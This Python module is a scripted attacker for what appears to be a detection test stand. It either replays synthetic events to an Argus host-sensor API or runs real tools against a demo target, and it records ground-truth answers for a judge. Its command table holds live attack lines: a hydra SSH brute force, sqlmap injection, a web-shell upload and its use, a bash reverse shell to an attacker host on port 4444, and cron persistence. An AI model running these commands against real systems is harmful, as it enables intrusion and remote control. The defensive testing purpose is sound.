"""Drive the scenarios and write the ground-truth answers.

Two modes:
  --replay URL   post each scenario's events to the Argus hostsensor ingest API (no attack tools,
                 no live target); used by the stand's lightweight path and by the tests.
  --stand TARGET run the real tools (nmap/gobuster/hydra/sqlmap/curl) against the demo target so
                 the host sensor produces genuine logs; only ever aimed at the demo target.

Both record, for every scored step, the wall-clock time the step was launched, the step label, the
ATT&CK technique, the target and the command — the "правильные ответы" the judge checks against.
"""
from __future__ import annotations

import argparse
import json
import subprocess
import sys
import urllib.request
from datetime import UTC, datetime

from .scenarios import HOST, SCENARIOS, Scenario, primary_steps


def build_batch(scn: Scenario, t0: datetime) -> dict:
    """The hostsensor ingest batch a sensor would POST for this scenario."""
    return {'sensor': {'host': HOST, 'id': HOST}, 'events': scn.build(t0)}


def answers_for(scn: Scenario, sent_at: datetime) -> list[dict]:
    out = []
    for st in primary_steps(scn):
        out.append({'scenario': scn.number, 'name': scn.name, 'step': st.label, 'technique': st.technique,
                    'target': st.target, 'command': st.command, 'sent_at': sent_at.isoformat(),
                    'expect_level': st.expect_level, 'expect_rules': list(st.expect_rules),
                    'expect_actions': list(st.expect_actions)})
    return out


def run(send, *, numbers=None, t0: datetime | None = None) -> list[dict]:
    """`send(batch)` posts one scenario's events (tests pass a TestClient-backed callable).
    Returns the ground-truth answer records, each stamped with the wall-clock launch time."""
    t0 = t0 or datetime.now(UTC)
    answers: list[dict] = []
    from datetime import timedelta
    for i, n in enumerate(numbers or sorted(SCENARIOS)):
        scn = SCENARIOS[n]
        sent_at = datetime.now(UTC)
        # Space the synthetic event times an hour apart so one scenario's risk has decayed before the
        # next — the same fresh-entity state `make attack S=<n>` gives when scenarios run one by one.
        send(build_batch(scn, t0 + timedelta(hours=i)))
        answers += answers_for(scn, sent_at)
    return answers


def write_answers(answers: list[dict], path: str) -> None:
    with open(path, 'w', encoding='utf-8', newline='\n') as fh:
        for a in answers:
            fh.write(json.dumps(a, ensure_ascii=False) + '\n')


def _http_send(api_url: str, api_key: str):
    url = api_url.rstrip('/') + '/api/v1/ingest/hostsensor'

    def send(batch: dict) -> None:
        data = json.dumps(batch).encode()
        req = urllib.request.Request(url, data=data, method='POST',  # noqa: S310 - fixed demo ingest URL
                                     headers={'Content-Type': 'application/json', 'X-API-Key': api_key})
        with urllib.request.urlopen(req, timeout=30) as resp:  # noqa: S310
            resp.read()

    return send


# Real attack tools, for --stand. Aimed only at the demo target. Missing tools are skipped with a note.
_STAND_CMDS: dict[int, list[list[str]]] = {
    1: [['nmap', '-sV', '-T4', '{t}'], ['gobuster', 'dir', '-u', 'http://{t}', '-w', '/usr/share/wordlists/dirb/common.txt', '-q']],
    2: [['hydra', '-l', 'root', '-P', '/usr/share/wordlists/rockyou.txt', '-t', '4', 'ssh://{t}']],
    3: [['sqlmap', '-u', 'http://{t}/vulnerabilities/sqli/?id=1&Submit=Submit', '--batch', '--level=2']],
    4: [['sh', '-c', 'curl -s -F "file=@/opt/attacker/shell.php" http://{t}/vulnerabilities/upload/ ; '
         'curl -s "http://{t}/hackable/uploads/shell.php?cmd=id"']],
    5: [['sh', '-c', 'curl -s "http://{t}/hackable/uploads/shell.php?cmd=bash+-i+>%26+/dev/tcp/{a}/4444+0>%261"']],
    6: [['sh', '-c', 'curl -s "http://{t}/hackable/uploads/shell.php?cmd=echo+cron+>>+/var/spool/cron/crontabs/www-data"']],
    7: [['sh', '-c', 'echo "scenario 7 is a slow multi-stage chain; run steps with pauses on the stand"']],
}


def run_stand(target: str, *, numbers=None) -> list[dict]:
    from .scenarios import ATTACKER
    answers: list[dict] = []
    for n in (numbers or sorted(SCENARIOS)):
        scn = SCENARIOS[n]
        sent_at = datetime.now(UTC)
        for argv in _STAND_CMDS.get(n, []):
            cmd = [a.replace('{t}', target).replace('{a}', ATTACKER) for a in argv]
            try:
                subprocess.run(cmd, timeout=180, check=False)  # noqa: S603 - fixed demo commands against the demo target
            except FileNotFoundError:
                print(f'  (skipped, tool not installed: {cmd[0]})', file=sys.stderr)
        answers += answers_for(scn, sent_at)
    return answers


def main(argv=None) -> int:
    p = argparse.ArgumentParser(description='AIR-sec scripted attacker')
    p.add_argument('--scenario', default='all', help='scenario number 1-7 or "all"')
    p.add_argument('--out', default='answers.jsonl', help='where to write the ground-truth JSONL')
    p.add_argument('--replay', metavar='API_URL', help='post synthetic events to this Argus URL (no attack tools)')
    p.add_argument('--key', default='', help='ingest API key (X-API-Key) for --replay')
    p.add_argument('--stand', metavar='TARGET', help='run real tools against this target host')
    args = p.parse_args(argv)

    numbers = None if args.scenario == 'all' else [int(args.scenario)]
    if args.stand:
        answers = run_stand(args.stand, numbers=numbers)
    elif args.replay:
        answers = run(_http_send(args.replay, args.key), numbers=numbers)
    else:
        p.error('choose --replay API_URL or --stand TARGET')
        return 2
    write_answers(answers, args.out)
    print(f'wrote {len(answers)} ground-truth answers to {args.out}')
    return 0


if __name__ == '__main__':
    raise SystemExit(main())
